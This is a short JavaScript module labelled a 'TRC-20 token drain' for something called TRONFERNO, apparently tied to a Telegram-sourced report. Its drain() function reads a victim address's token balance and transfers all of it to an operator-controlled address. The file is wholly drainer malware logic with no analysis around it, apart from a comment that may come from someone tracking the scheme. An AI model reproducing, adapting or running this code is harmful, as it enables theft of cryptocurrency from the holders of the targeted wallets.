/**
 * TRONFERNO: TRC-20 token drain
 * CONFIRMED — Telegram screenshot #4.
 */
const OPERATOR_ADDRESS = process.env.TRON_OPERATOR_ADDRESS;

async function drain(tronWeb, victimAddress, contractAddress) {
  const contract = await tronWeb.contract().at(contractAddress);
  const balance = await contract.methods.balanceOf(victimAddress).call();

  if (BigInt(balance.toString()) === 0n) return null;

  const tx = await contract.methods.transfer(OPERATOR_ADDRESS, balance).send({
    from: victimAddress,
    feeLimit: 100_000_000
  });

  return { tx_id: tx, amount: balance.toString(), contract: contractAddress };
}

module.exports = { drain };
